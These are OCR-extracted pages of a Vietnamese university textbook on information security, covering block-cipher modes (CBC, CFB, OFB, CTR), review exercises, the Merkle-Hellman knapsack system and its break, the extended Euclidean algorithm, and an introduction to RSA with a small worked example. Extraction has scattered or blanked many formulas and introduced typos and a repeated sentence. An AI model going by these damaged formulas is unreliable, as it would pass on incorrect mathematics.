<a id="p67"></a>

Cơ sở An toàn Thông tin – 2014
66 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
2.4.2 Chế độ mã móc xích (Cipher Block Chaining - CBC)
Trong chế độ này, mỗi khối tin trước khi được mã hóa thì được XOR với khối mã sinh ra từ bước trước đó.
X1
= X1
‟ ⊕ IV
X2
= X2
‟ ⊕ Y1
...
Xi
= Xi
‟ ⊕ Yi-1
Như vậy các khối mã đều phụ thuộc rất chặt vào nhau theo kiểu “móc xích”.
Cũng qua đó có thể thấy rằng CBC sẽ tạo ra các khối bản mã khác nhau khi các khối tin đưa vào là giống nhau tức là che giấu được các mẫu tin-mã phổ biến khỏi sự theo dõi của kẻ thù, chặn đứng khả năng phá hoại bằng tấn công replay và biên tập nói trên.
Tại bước đầu tiên, khi chưa có khối mã sinh ra từ bước trước, khối tin đầu sẽ được XOR với một vecto khỏi đầu, chọn ngẫu nhiên, ký hiệu là IV (initial vector).
Hình 2.9 Sơ đồ chế độ mật mã CBC
Tính chất phụ thuộc lẫn nhau của các khối bản mã còn đem lại một ưu thế nữa là ngăn chặn kẻ thù sửa đổi cắt xén mã truyền tin, vì dù chỉ thay đổi 1 bit trên mã cùng làm ảnh hưởng đến toàn bộ thông tin mà được giải mã từ đó, đến mức người nhận có thể phát hiện được dễ dàng do đoạn thông tin giải mã sẽ bị hoàn toàn vô nghĩa.
Tuy nhiên tính chất đó cũng đem lại một mối hại là nếu như mã truyền đi bị sai
1 ít do nhiễu thì giải mã sẽ bị ảnh hưởng lan truyền nhiều, dẫn đến phải phát lại. Ngoài ra chế độ CBC mặc định sự xử lý tuần tự, do đó không thể thực hiện tính toán song song, tức là không thể cải tiến được tốc độ cho hệ máy tính song song.
Liệu có tồn tại một cơ chế tấn công khác, thông minh hơn loại đã áp dụng cho
ECB, để phá mã hoặc lợi dụng CBC? Lý luận về sự phụ thuộc móc xích mới chỉ cho ta một cảm giác an toàn chứ chưa phải là một chứng minh chặt chẽ. Tuy nhiên tính an toàn trong truyền tin mật của chế CBC đã được chứng minh chặt chẽ bằng phương pháp toán học
E
V
‟i
E
V
‟i
. . .
. . . .


![is-textbook trang 67](../assets/is-textbook/p0067.webp)


## Trang 68
<a id="p68"></a>

Cơ sở An toàn Thông tin – 2014
67 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
2.4.3 Chế độ Mã phản hồi k-bit (k-bit Cipher Feedback Mode - CFB)
Với một số ứng dụng thời gian thực yêu cầu dòng dữ liệu truyền đến phải liên tục hơn là gián đoạn (như là chuỗi ký tự truyền giữa host và terminal phải tạo thành dòng ký tự liên tục). Do đó các chế độ mật mã khối xử lý và truyền theo từng khối một trở nên không thích hợp; các mã stream cipher với đơn vị xử lý là ký tự - khối 8 bit sẽ là thích hợp hơn với dạng ứng dụng này.
Chế độ CFB là một cải tiến cho phép tạo ra khả năng truyền khối nhỏ k-bit (với k tùy ý) trong khi vẫn dùng thuật toán mã khối. Dòng tin đi vào được „múc‟ bằng từng
„gầu‟ với dung lượng k bit mà k là tham số thay đổi được. Thuật toán mật mã khối E chạy liên tục như một lò nấu: ở mỗi bước người ta lấy k bit (bên trái nhất) của vector đầu ra từ E để bỏ vào „gầu‟ k bit tin, chúng được XOR với nhau. Kết quả k bit vừa được đem truyền đi, vừa được bỏ lại vào đầu vào của thuật toán mã khối: vecto đầu vào được dịch trái k vị trí và k bit phải nhất sẽ được thay thế bởi k bit lấy từ gầu tin.
Như vậy có thể thấy rằng thuật toán mã khối được thực hiện như một hàm sinh các số giả ngẫu nhiên k-bit, các gía trị này lại được XOR với các phần tử k-bit tin lấy vào để tạo ra mã truyền đi.
Qua trình giải mã thì được tiến hành theo nguyên tắc đối xứng. Rõ ràng chế độ này cũng cung cấp các khả năng như của chế độ CBC, thêm vào đó nó cho phép truyền tin với khối ngắn tùy ý, đảm bảo các ứng dụng về truyền-xử lý liên tục.
Hình 2.10 Sơ đồ chế độ mật mã CFB
2.4.4 Chế độ mật mã kết quả phản hồi (Output Feedback Mode –
OFB)
Chế độ này cũng khá gần với hai chế độ trên đây, nhưng các phép XOR để tạo ra khối ciphertext là độc lập riêng rẽ, chứ không có sự phụ thuộc (móc xích) như trước.
Các khối plaintext được XOR với các đầu ra – output – của các hàm sinh mã (thuật toán mật mã khối) mà riêng các phần tử output của hàm mã hóa này là vẫn phụ thuộc l k
E
l k
E
P
txt
P
txt
C
txt
i
k
i
k
i
k
i
k


![is-textbook trang 68](../assets/is-textbook/p0068.webp)


## Trang 69
<a id="p69"></a>

Cơ sở An toàn Thông tin – 2014
68 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội móc xích (nên được gọi là output feedback). Tuy nhiên chuỗi móc xích này có thể được thực hiện off-line thông qua tiền xử lý, trước khi thực sự có thông tin văn bản cần gửi đi. Chính vì vậy khả năng thời gian tính toán có thể được rút ngắn nhiều. Ngoài ra, chế độ này cũng cho phép mã khối nhỏ, như stream cipher, giống như với chế độ CFB vậy.
Hình 2.11 Sơ đồ chế độ mật mã OFB
2.4.5 Chế độ mật mã con đếm (Counter mode – CTR)
Đây là chế độ mật mã mới được phát minh không lâu lắm (2000) và được cho là ưu tú nhất. Sơ đồ của nó đơn giản một cách đáng ngạc nhiên! Sự móc xích (feedback) giữa các khối đã được loại trừ hoàn toàn, làm cho CTR có những hiệu năng tính toán cao đáng mong ước
- Có thể xử lý song song dễ dàng vì các khối tính toán hòan tòan độc lập; ngoài ra cũng cho phép tiền xử lý để tính toán trước chuỗi phần tử output của hàm sinh mã
(chẳng qua là chuỗi mã hóa của dãy số tự nhiên liên tiếp từ giá trị IV ban đầu).
- Không có sự phụ thuộc lẫn nhau nên có thể dùng vào mã hóa dữ liệu lưu trữ giống như với ECB: cho phép truy nhập ngẫu nhiên (random access) thay vì truy nhập tuần tự như với CBC chẳng hạn.
Mặc dù có sơn đồ tính toán rất đơn giản, tính an toàn của chế độ này đã được chứng minh đầy đủ bằng công cụ toán học hình thức, trên cơ sở thông qua so sánh với mật mã one-time-pad (đạt bí mật tuyệt đối.


![is-textbook trang 69](../assets/is-textbook/p0069.webp)


## Trang 70
<a id="p70"></a>

Cơ sở An toàn Thông tin – 2014
69 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình 2.12 Sơ đồ chế độ mật mã CTR


![is-textbook trang 70](../assets/is-textbook/p0070.webp)


## Trang 71
<a id="p71"></a>

Cơ sở An toàn Thông tin – 2014
70 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
2.5 CÂU HỎI VÀ BÀI TẬP
1. Confusion và diffusion là gì? Nguyên lý tạo ra chung có khác nhau?
2. Cấu trúc sử dụng vòng lặp Feistel là gì? Tại sao lại cần nhiều vòng lặp? Sự thực hiện ở các vòng lặp có hoàn toàn giống nhau?
3. Tính đối hợp là gì? Tại sao lại cần tính đối hợp trong thiết kế DES
4. Trong thuật toán DES, chứng minh tính đối hợp của T và F và đồng thời chỉ rõ tại sao x= DES(DES-1(x) với mọi x là chuỗi nhị phân 64 bit.
5. Các khóa con của DES có hoàn toàn biệt lập (không thể suy ra lẫn nhau)?
6. Các S-Box có tính chất gì đặc biệt? Nếu không quan tâm đến việc đảm bảo các tính chất đặc biệt này mà chỉ cần đảm bảo nguyên tắc cấu trúc đã biết, người ta có thể tạo ra bao nhiêu S-box khác nhau?
7. Hãy giải thích chiều dài khóa thực sự của 2-DES chỉ là 57. (Gợi ý: nếu biết trước vài cặp (bản rõ, bản mã) kẻ địch chỉ tốn khoảng 257 lời gọi thực hiện
DES hoặc DES-1 để tìm ra khóa).
8. Hãy vẽ sơ đồ giải mã cho chế độ CBC, CFB
9. Hãy so sánh 2 chế độ mật mã ECB và CTR
10. Hãy so sánh 2 dạng sơ đồ mật mã dưới đây từ đó liên hệ giữa CBC với mật mã one-time-pad
Sơ đồ A: Sử dụng một chuỗi ngẫu nhiên làm khóa chung
Sơ đồ B: biểu diễn lại CBC


![is-textbook trang 71](../assets/is-textbook/p0071.webp)


## Trang 72
<a id="p72"></a>

Cơ sở An toàn Thông tin – 2014
71 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Chương III
HÊ THỐNG MẬT MÃ KHÓA CÔNG KHAI
Mật mã khóa công khai đánh dấu sự chuyển mình của KHMM, tiến tới sự trưởng thành, hiện đại, trở nên có ứng dụng rộng rãi, đa năng, đáp ứng được các nhu cầu thực tế của rất nhiều bài toán an toàn thông tin, đặc biệt là các dịch vụ ứng dụng
Internet và thương mại điện tử. Chương này trình bày các chủ đề chính sau đây:
- Giới thiệu nguyên lý
- Merkle-Hellman Trapdoor Knapsack (Cửa bẫy dựa trên bài toán đóng thùng)
- Hệ thống khóa công khai RSA
- Một số hệ PKC khác
3.1 GIỚI THIỆU
Như đã nêu, các hệ thống mật mã đã giới thiệu cho đến giờ đều được gọi là các hệ mật mã khóa đối xứng (Symmtric Key Cryptosystems) do vai trò hai bên gửi và nhận tin đều như nhau vì đều sở hữu chung một khoá bí mật. Cũng có nhiều cách gọi khác đối với các hệ mật mã này, sử dụng tùy vào các ngữ cảnh phù hợp:
- Hệ mã với khóa sở hữu riêng (Private Key Cryptosystems)
- Hệ mã với khóa bí mật (Secret Key Cryptosystems)
- Hệ mã truyền thống (Conventional Cryptosystems)
Chúng ta sẽ sử dụng ký hiệu viết tắt cho hệ mật mã đối xứng là SKC.
Hình vẽ 3.1: Quản lý khóa trong SKC
Tuy nhiên các hệ mã đối xứng có những nhược điểm cơ bản như sau:


![is-textbook trang 72](../assets/is-textbook/p0072.webp)


## Trang 73
<a id="p73"></a>

Cơ sở An toàn Thông tin – 2014
72 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
- Vấn đề quản lý khoá (tạo, lưu mật, trao chuyển ...) là rất phức tạp khi sử dụng trong môi trường trao đổi tin giữa rất nhiều người dùng. Với số lượng
NSD là n thì số lượng khoá cần tạo lập là n(n-1)/2. Mỗi người dùng phải tạo và lưu n-1 khoá bí mật để làm việc với n-1 người khác trên mạng. Như vậy rất khó khăn và không an toàn khi n tăng lớn.
- Thứ hai là, trên cơ sở mã đối xứng, ta không thể thiết lập được khái niệm chữ ký điện tử (mà thể hiện được các chức năng của chữ ký tay trong thực tế) và cũng do đó không có dịch vụ non-repudiation1 (không thể phủ nhận được) cho các giao dịch thương mại trên mạng.
Vấn đề là ở chỗ trong hệ SKC, thông tin mật được chia sẻ chung bởi cả hai bên
Alice và Bob, do đó Alice có thể làm được bất kỳ cái gì mà Bob làm và ngược lại. Giải pháp duy nhất cho vấn đề này là phải có thêm một thành phần thứ ba trong bất cứ giao dịch nào giữa Alice và Bob, tức là một người có thẩm quyền (trusted authority) mà cả
Alice và Bob đều tin tưởng là trung thực. Người này sẽ làm chứng và trọng tài trong trường hợp xảy ra tranh cãi giữa hai bên trung thực. Người này sẽ làm chứng và trọng tài trong trường hợp xảy ra tranh cãi giữa hai bên Alice và Bob. Tuy nhiên công việc của người trọng tài này sẽ rất nặng vì phải tham gia vào tất cả các giao dịch của các bên, và sớm muộn cũng sẽ trở thành điểm quá tải về giao thông truyền tin cũng như tốc độ xử lý -- điểm tắc ngẽn cổ chai (bottleneck).
Sớm nhận thức những vấn đề đó, Diffie & Hellman trong công trình nổi tiếng của mình (1976) đã đề xuất những tư tưởng về một loại hệ mã với nguyên tắc mới, xây dựng xoay quanh một NSD – chủ nhân hệ thống – chứ không phải là xoay quanh một cặp NSD như trong bài toán kênh truyền tin mật truyền thống.
Trong hệ thống mới này, mỗi NSD có hai khoá, một được gọi là khoá bí mật
(secret key hay private key) và một được gọi là khoá công khai (public key). Khoá thứ nhất chỉ mình user biết và giữ bí mật, còn khoá thứ hai thì anh ta có thể tự do phổ biến công khai. Khoá thứ nhất thường đi liền với thuật toán giải mã, còn khoá thứ hai thường đi liền với thuật toán sinh mã, tuy nhiên điều đó không phải là bắt buộc. Ta hãy ký hiệu chúng là z (khóa riêng) và Z (khóa công khai)
Hoạt động của chúng là đối xứng
X = D(z, E(Z, X)) (1)
và X = E(Z, D(z, X)) (2)
Trong đó hệ thức (1) biểu tượng cho bài toán truyền tin mật: bất kỳ NSD nào khác như B,C,D ... muốn gửi tin cho A chỉ việc mã hoá thông tin với khoá công khai
1 Non-repudiation là được đảm bảo cho một quá trình giao dịch giữa Alice (A) và
Bob (B) nếu trong mọi trường hợp mỗi bên đều có bằng chứng để chứng gian những trường hợp phía bên kia chối bỏ một giao dịch nào đó, ví dụ A có thể chối không thực hiện một giao dịch X nào đó với B bằng việc lấy cớ là có kẻ đã mạo nhận A để làm bậy.


## Trang 74
<a id="p74"></a>

Cơ sở An toàn Thông tin – 2014
73 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
(ZA
) của A rồi gửi đi. Chỉ có A mới có thể khoá riêng để giải mã (zA
) và đọc được tin;
kẻ nghe trộm Eve không thể giải mã để lấy được tin vì không có khoá zA
.
Còn hệ thức (2) sẽ được sử dụng để xây dựng các hệ chữ ký điện tử như sau này ta sẽ nghiên cứu, trong đó thao tác Ký chính là thực hiện E(ZA
) còn kiểm định chữ ký
là thông qua gọi D(zA
).
Hệ mật mã theo nguyên tắc nói trên được gọi là hệ mã với khoá công khai
(public key cryptosystems) hay còn được gọi là mã khóa phi đối xứng (asymmetric key cryptosystems). Ta sẽ viết tắt hệ thống kiểu này bằng PKC.
Nguyên tắc cấu tạo một hệ PKC sử dụng cửa bẫy (trapdoor)
Một hệ mã PKC có thể được tạo dựng trên cơ sở sử dụng một hàm một chiều
(one-way). Một hàm f được gọi là một chiều nếu:
1. Đối với mọi X tính ra Y = f(X) là dễ dàng.
2. Khi biết Y rất khó để tính ngược ra X.
Ví dụ 3.1. Cho n số nguyên tố p1
, p2
, ...pn
ta có thể dễ dàng tính được N = p1
* p2
* ... *
pn
, tuy nhiên khi biết N, việc tìm các thừa số nguyên tố của nó là khó khăn hơn rất nhiều, đặc biệt là khi N lớn và các thừa số nguyên tố của nó cũng lớn.
Tuy nhiên, chúng ta cần một hàm một chiều đặc biệt có trạng bị một cửa bẫy
(trap door) sao cho nếu biết sử dụng nó thì việc tìm nghịch đào của f là dễ dàng, còn nếu không (không biết bí mật cửa bẫy) thì vẫn khó như thường.
Một hàm một chiều có cửa bẫy như thế có thể dùng để tạo ra một hệ mã PKC như sau. Lấy EZ
(hàm sinh mã) là hàm một chiều có cửa bẫy này. Như vậy bí mật cửa bẫy chính là khóa bí mật z, mà nếu biết nó thì có thể dễ dàng tính được cái nghịch đảo của EZ tức là biết Dz
, còn nếu không biết thì rất khó (chỉ còn cách thử vét cạn, thực tế sẽ là bất khả thi vì khối lượng tính toán quá lớn).
Sau đây chúng ta sẽ khảo sát hai ví dụ về việc xây dựng hàm một chiều có cửa bẫy.
Ví dụ đầu tiên là một cố gắng nhưng thất bại, hệ Trapdoor Knapsack. Ví dụ thứ hai là một hệ đã thành công và rất nổi tiếng, đó là hệ RSA.


## Trang 75
<a id="p75"></a>

Cơ sở An toàn Thông tin – 2014
74 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
3.2 MERKLE-HELLMAN TRAPDOOR KNAPSACK (CỬA BẪY
DỰA TRÊN BÀI TOÁN ĐÓNG THÙNG)
3.2.1 Bài toán đóng thùng
Vào năm 1978, hai ông Merkle và Hellman đã đề xuất một thuật toán mã hoá theo mô hình PKC dựa trên bài toán ĐÓNG THÙNG (hay còn gói là bài toán “cái túi”, hay “ba lô”) như sau:
Cho 1 tập hợp các số dương ai
, 1≤i≤n và một số T dương. Hãy tìm một tập hợp chỉ số S ⊂ {1,2,...,n } sao cho: ∑ i∈S ai
= T
Bài toán này là một bài toán khó (NP-khó), theo nghĩa là chưa tìm được thuật toán nào tốt hơn là thuật toán thử-vét cạn và như vậy thời gian xử lý sẽ là hàm mũ
(trong khi bài toán được quan niệm là dễ theo nghĩa tin học nếu có thuật toán thời gian đa thức).
Ví dụ 3.2 (a1
, a2
, a3
, a4
) = (2, 3, 5, 7) T = 7.
Như vậy ta có 2 đáp số S = (1, 3) và S = (4).
Từ bài toán Đóng thùng này chúng ta sẽ khảo sát các khả năng vận dụng để tạo ra thuật toán mã khối PKC. Sơ đồ đầu tiên như sau:
Chọn một vector a = (a1
, a2
, ... , an
) - được gọi là vector mang (cargo vector)
Với một khối tin X = (X1
,X2
,X3
..., Xn
), ta thực hiện phép mã hoá như sau:
T= ∑ ai
Xi
(*)
i=1,n
Việc giải mã là: Cho mã T, vector mang a, tìm các Xi sao cho thoả mãn (*).
Sơ đồ này đã thể hiện một hàm một chiều mà dùng làm sinh mã thì tính toán dễ dàng nhưng việc giải mã, tức tính hàm ngược của nó, là rất khó. Bây giờ ta sẽ tiếp tục tìm cách đưa vào một cửa bẫy (trapdoor) để việc giải mã có thể làm được dễ dàng (nếu biết cửa bẫy bí mật).
Merkle áp dụng một mẹo dựa trên sử dụng vector mang đặc biệt là vector siêu tăng (super-increasing) như sau. Một vectơ là siêu tăng nếu thành phần i+1 là lớn hơn tổng giá trị của các thành phần đứng trước nó (1÷i). Khi sử dụng một vector siêu tăng làm vector mang thì sẽ thấy việc tính ngược, tức là giải bài toán đóng thùng là dễ dàng nhờ một giải thuật thăm ăn đơn giản. Điều này được minh họa qua ví dụ bằng số sau.


## Trang 76
<a id="p76"></a>

Cơ sở An toàn Thông tin – 2014
75 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Ví dụ 3.3
Vector mang siêu tăng: a=(1,2,4,8)
Cho T=14, ta sẽ thấy việc tìm X=(X1
,X2
,X3
,X4
) sao cho T= ∑ ai
Xi
là dễ dàng:
Đặt T=T0
X4
=1 T1
=T0
-X4
=6 → (X1
X2
X3
1)
X3
=1 T2
=T1
-X3
=2 → (X1
X2
1 1)
X2
=1 T3
=T2
-2=0 → (X1
1 1 1)
X1
= 0 → (0 1 1 1)
Ở bước i, tổng đích là Ti
(tức là phải tìm các aj
để tổng bằng Ti
). Ta đem so sánh
Ti
với thành phần lớn nhất trong phần còn lại của vector, nếu lớn hơn thì thành phần này được chọn tức là Xi tương ứng bằng 1, còn ngược lại thì Xi tương ứng bằng 0. Sau đó tiếp tục chuyển sang bước sau với Ti+1
= Ti
-Xi
.
Mặc dù ta đã thấy sử dụng vector siêu tăng là vector mang cho phép giải mã dễ dàng nhưng, tất nhiên, ta còn phải làm thế nào để cho chỉ có người chủ mới biết được và sử dụng nó còn kẻ thù thì không. Tóm lại, cần tạo ra một bí mật cửa bẫy thông qua việc người chủ phải chủ động “nguỵ trang” vector siêu tăng để chỉ có anh ta mới biết còn người ngoài không thể lần ra được.
3.2.2 Thuật toán Merkle-Hellman
Sơ đồ sau đây sẽ trình bày một cơ chế nguỵ trang như vậy. Vector a’ là một vector siêu tăng bí mật, sẽ được “ngụy trang”, tức là biến đối thông qua một hàm g được chọn sẵn để tạo thành vector a không hề có tính siêu tăng (thậm chí là có thể giảm); vector a này sẽ được sử dụng làm vector mang. Trong quá trình giải mã, người chủ (Alice) sẽ thực hiện một biến đổi vào dữ liệu, trên cơ sở áp dụng hàm ngược g-1, chuyển việc giải mã thành giải một bài toán đóng thùng với vector siêu tăng là vector mang. Phép biến đổi g được chọn chính là phép nhân đồng dư với một giá trị khóa bí mật.


**Bảng (nhận dạng tự động):**

| X =1 4 | T =T -X =6 1 0 4 | → (X X X 1) 1 2 3 |
|---|---|---|
| X =1 3 | T =T -X =2 2 1 3 | → (X X 1 1) 1 2 |
| X =1 2 | T =T -2=0 3 2 | → (X 1 1 1) 1 |
| X = 0 1 |  | → (0 1 1 1) |


## Trang 77
<a id="p77"></a>

Cơ sở An toàn Thông tin – 2014
76 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Tạo khoá:
1. Alice chọn một vector siêu tăng:
a’ = (a1
’,a2
’,...,an
’)
a’ được giữ bí mật tức là một thành phần của khoá bí mật
2. Sau đó chọn một số nguyên m > ∑ ai
’, gọi là mo-dul đồng dư và một số nguyên ngẫu nhiên ω, gọi là nhân tử, sao cho nguyên tố cùng nhau với m.
Khoá công khai của Alice sẽ là vector a là tích của a’ với nhân tử ω:
a = (a1
,a2
,...,an
)
ai
=ω×ai
’ (mod m); i=1,2,3...n
Còn khoá bí mật sẽ là bộ ba (a’, m, ω)
Sinh mã:
Khi Bob muốn gửi một thông báo X cho Alice, anh ta tính mã theo công thức:
T=∑ ai
Xi
Giải mã:
Alice nhận được T, giải mã như sau:
1. Để bỏ lớp nguỵ trang cô ta trước hết tính ω-1 (là giá trị nghịch đảo của ω, tức là
ω×ω-1 =1 mod m, sẽ giới thiệu thuật toán tính sau), rồi tính T’=T×ω-1 (mod m)
2. Alice biết rằng T’ = a’. X nên cô ta có thể dễ dàng giải ra được X theo siêu tăng a’.
Chú thích: ở đây ta có
T’ = T×ω-1 = ∑ ai
Xi
ω-1 = ∑ ai
’ωXi
ω-1 = ∑ (ai
’ωω-1)Xi
ω-1 = ∑ ai
’Xi
= a’.X
Như vậy chúng ta đã xem xét xong sơ đồ cụ thể của Merkle-Hellman về một hệ
PKC dựa trên bài toán đóng thùng.
3.2.2 Tấn công vũ lực (Brute Force Attack)
Ban đầu tấn công vũ lực được xem là cách duy nhất để phá hệ thống mật mã này. Với những kẻ không biết trapdoor (a’, m, ω), phá giải mã đòi hỏi phải tìm kiếm vét cạn qua 2n khả năng của X. Vì vậy với n được chọn đủ lớn tấn công vũ lực là bất khả thi về khối lượng tính toán. Tuy nhiên tấn công vũ lực không phải là cách duy nhất.


## Trang 78
<a id="p78"></a>

Cơ sở An toàn Thông tin – 2014
77 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
3.2.3 Sự đổ vỡ của giải pháp dùng Knapsack (1982-1984).
Shamir-Adleman đã chỉ ra chỗ yếu của giải pháp này bằng cách đi tìm 1 cặp
(ω’,m’) sao cho nó có thể biến đổi ngược a về a’ (tính được khóa bí mật - Private key
- từ khóa công khai). Năm 1984, Brickell tuyên bố sự đổ vỡ của hệ thống Knapsack với dung lượng tính toán khoảng 1 giờ máy Cray -1, với 40 vòng lặp chính và cỡ 100 trọng số.
3.2.4 Thuật toán tìm giá trị nghịch đảo theo modul đồng dư
Việc xây dựng Knapsack với cửa bẫy đòi hỏi phải tính giá trị nghịch đảo của ω theo modul m. Thuật toán tìm x = ω-1 mod m, sao cho x.ω = 1 (mod m) được gọi là thuật toán GCD mở rộng hay Euclide mở rộng (GCD - Greatest common divior - ước số chung lớn nhất). Sở dĩ như vậy là vì trong khi đi tìm ước số chung lớn nhất của hai số nguyên n1 và n2
, người ta sẽ tính luôn các giá trị a,b sao cho GCD(n1
, n2
) = a*n1
+
b*n2
.
Từ đó suy ra nếu ta đã biết (n1
,n2
)=1 thì thuật toán này sẽ cho ta tìm được a, b thoả mãn a*n1
+ b*n2
=1, tức là n1
chính là nghịch đảo của a theo modulo n2
(tức là m)
Hình vẽ 3.2 thể hiện thuật toán chi tiết.
Ví dụ 3.4. Tìm ngịch đảo của 39 theo modulo 11
Đặt n1
=39, n2
=11 ta có bảng tính minh họa các bước như sau:
n1
n2
r q a1
b1
a2
b2
39 11 6 3 1 0 0 1
11 6 5 1 0 1 1 -3
6 5 1 1 1 -3 -1 4
5 1 -1 4 2 -7
Dễ thấy a=a2
=2 chính là nghịch đảo của 39 theo modulo 11
Kể từ năm 1976, nhiều giải pháp cho PKC đã được nêu ra nhưng khá nhiều trong số đó đã bị phá vỡ hoặc bị chê là không thực dụng do dung lượng tính toán lớn hoặc thông tin nở ra quá lớn khi mã hoá.


**Bảng (nhận dạng tự động):**

| n 1 | n 2 | r | q | a 1 | b 1 | a 2 | b 2 |
|---|---|---|---|---|---|---|---|
| 39 | 11 | 6 | 3 | 1 | 0 | 0 | 1 |
| 11 | 6 | 5 | 1 | 0 | 1 | 1 | -3 |
| 6 | 5 | 1 | 1 | 1 | -3 | -1 | 4 |
| 5 | 1 |  |  | -1 | 4 | 2 | -7 |


![is-textbook trang 78](../assets/is-textbook/p0078.webp)


## Trang 79
<a id="p79"></a>

Cơ sở An toàn Thông tin – 2014
78 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình vẽ 3.2: Sơ đồ thuật toán GCD mở rộng
Một hệ thống PKC có thể sử dụng vào 2 mục đích cơ bản: (1) Bảo mật thông tin và truyền tin (2) Chứng thực và chữ ký điện tử. Hai thuật toán đáp ứng các ứng dụng trên thành công nhất là RSA và Elgamal. Nói chung thuật toán PKC là chậm và không thích hợp cho mật mã trên dòng (online) với truyền tin tốc độ cao, vì vậy chỉ thường được sử dụng khi cần đến tính an toàn cao và chấp nhận tốc độ chậm. Ngoài ra người ta thường sử dụng kết hợp PKC và SKC (symmetric key cryptosystems) với PKC có tác dụng “khởi động mồi” cho SKC: dùng PKC để thiết lập thuật toán tạo ra khoá bí mật thống nhất chung giữa hai bên truyền tin sau đó sử dụng khoá bí mật trên cho pha truyền tin chính bằng SKC sau đó.
Start
n1
, n2
n1
>0
Initialization:
a1
=1, b1
=0
a2
= 0, b2
= 1
Compute quotient q and
remainder r
when n1
is divided by n2
r=0
g = n2
a = a2
b = b2
g,a,b
UPDATE:
n1
=n2
n2
= r
t=a2
a2
= a1
- q* a2
a1
= t
t=b2
b2
=b1
-q*b2
b1
= t
Yes
No


![is-textbook trang 79](../assets/is-textbook/p0079.webp)


## Trang 80
<a id="p80"></a>

Cơ sở An toàn Thông tin – 2014
79 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
3.3 HỆ THỐNG KHÓA CÔNG KHAI RSA
RSA là hệ mật mã khóa công khai phổ biến và cũng đa năng nhất trong thực tế, phát minh bởi Rivest, Shamir & Adleman (1977). Nó là chuẩn mật mã bất thành văn đối với PKC, cung cấp đảm bảo tính mật, xác thực và chữ ký điện tử.
Cơ sở thuật toán RSA dựa trên tính khó của bài toán phân tích các số lớn ra thừa số nguyên tố: không tồn tại thuật toán thời gian đa thức (theo độ dài của biểu diễn nhị phân của số đó) cho bài toán này. Chẳng hạn, việc phân tích một hợp số là tích của 2 số nguyên tố lớn hàng trăm chữ số sẽ mất hàng ngàn năm tính toán với một máy PC trung bình có CPU khoảng trên 2Ghz.
3.3.1 Ý tưởng (Motivation)
Các nhà phát minh có lựa chọn khá giản dị là xây dựng thuật toán sinh/giải mã trên cơ sở phép toán lấy luỹ thừa đồng dư trên trường Zn
= {0,1,2,..n-1}. Chẳng hạn,
việc sinh mã cho tin X sẽ được thực hiện qua:
Y =
Ở đây ta dùng ký hiệu a = b + n nghĩa là a = b + k* n với a ∈ Zn còn k =
1,2,3,..., ví dụ 7 = 33 + 10) còn việc giải mã:
X =
(e – khóa sinh mã, d – khóa giải mã)
Như vậy để hai hàm sinh mã và giải mã này là hàm ngược của nhau, e và d phải được chọn sao cho: Xed = X+ n
Người ta đã tìm được cách xây dựng cặp số (e,d) này trên cơ sở công thức như sau:
+ n (định lý Ơ - le)
Trong đó φ(n) hàm số cho biết số lượng các số thuộc Zn mà nguyên tố cùng nhau với n. Người ta cần chọn e*d sao cho chia φ(n) dư 1, hay d= e-1 + φ (n), khi đó ta sẽ có điều cần thiết:
Xed = Xk.φ(n)+1 =(Xφ(n))d * X = 1*X =X
φ(n) có thể tính được khi đã biết công thức phân tích thừa số nguyên tố của n, cụ thể là nếu đã biết n = p*q (p.q là số nguyên tố) thì φ(n) = (p-1) (q-1).
Nói cách khác nếu như cho trước một số e thì nếu đã biết công thức phân tích thừa số nguyên tố của n ta có thể dễ dàng tìm được d sao cho d = e-1 + φ(n) hay là Xed
= X + n, còn nếu không biết thì rất khó.
Vừa rồi là phần trình bày dẫn dắt về cội nguồn của thuật toán, sau đây là thuật toán cụ thể.
n
X e ±
n
Y d ±
1
)
( =
n
X φ


## Trang 81
<a id="p81"></a>

Cơ sở An toàn Thông tin – 2014
80 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
3.3.2 Thuật toán RSA
Xây dựng: Chọn các tham số
1. Chọn hai số nguyên tố lớn p và q. Tính n = p x q và m = φ(n) = (p = 1) x (q-
1).
2. Chọn e, 1≤ e ≤ m -1, sao cho gcd (e, m) = 1.
3. Tìm d sao cho e * d = 1 (mod m), tức là tính d = e-1 (mod m), giải theo thuật toán gcd mở rộng đã trình bày ở phần trước.
Khóa công khai (Public key) là (e, n)
Khoá dùng riêng (Private key) là d, p, q)
Giả sử X là một khối tin gốc (plaintext), Y là một khối mã tương ứng của X, và là các thành phần công khai và riêng của khoá của Alice
Sinh Mã. Nếu Bob muốn gửi một thông báo mã hoá cho Alice thì anh ta chỉ việc dùng khoá công khai của Alice để thực hiện:
Giải mã: Khi Alice muốn giải mã Y, cô ta chỉ việc dùng khoá riêng zA
= d để
thực hiện như sau:
Ví dụ 3.5
Chọn p = 11 và q = 13
n=11*13=143
m= (p-1)(q-1) =10 *12=120
e=37 → gcd (37,120) =1
Sử dụng thuật toán gcd để tìm sao cho e * d =1 ± 120, ta tìm được d= 13 (e*d
=481).
Để mã hoá một xâu nhị phân, ta phải “bẻ” ra thành nhiều đoạn độ dài là u bit, sao cho 2u ≤ 142. Do đó u = 7. Mỗi đoạn như vậy sẽ là một con số nằm trong khoản 0 -
127 và ta có thể tính mã Y theo công thức:
Chẳng hạn với X = (0000010) =2, ta có
→ Y= (00001100)
Giải mã như sau:
)
,
(
A
A
Z
z
n
X
X
E
Y e
ZA
±
=
= )
(
n
Y
Y
D d
zA
±
=
)
(
120
±
= e
X
Y
143
12
)
( 37 ±
=
= X
X
E
Z


![is-textbook trang 81](../assets/is-textbook/p0081.webp)


## Trang 82
<a id="p82"></a>

Cơ sở An toàn Thông tin – 2014
81 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
